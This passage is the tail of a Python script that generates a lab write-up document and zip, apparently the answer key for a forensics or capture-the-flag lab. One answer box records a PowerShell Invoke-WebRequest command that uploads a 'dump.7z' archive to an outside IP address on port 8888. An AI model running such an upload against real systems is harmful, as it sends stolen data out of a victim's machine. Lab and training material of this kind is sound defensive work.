    add_answer_box(doc, 'Invoke-WebRequest -Uri 3.147.237.39:8888 -Method POST -InFile "dump.7z" -usebasicparsing; 3.147.237.39:8888')

    docx_path = OUT_DIR / "Beta_Gamer_Lab_Writeup.docx"
    doc.save(docx_path)
    return docx_path


def main():
    prepare_images()
    md_text = build_github_markdown()
    zip_path = build_zip(md_text)
    docx_path = build_docx()
    print(f"ZIP created: {zip_path} ({zip_path.stat().st_size} bytes)")
    print(f"DOCX created: {docx_path} ({docx_path.stat().st_size} bytes)")


if __name__ == "__main__":
    main()
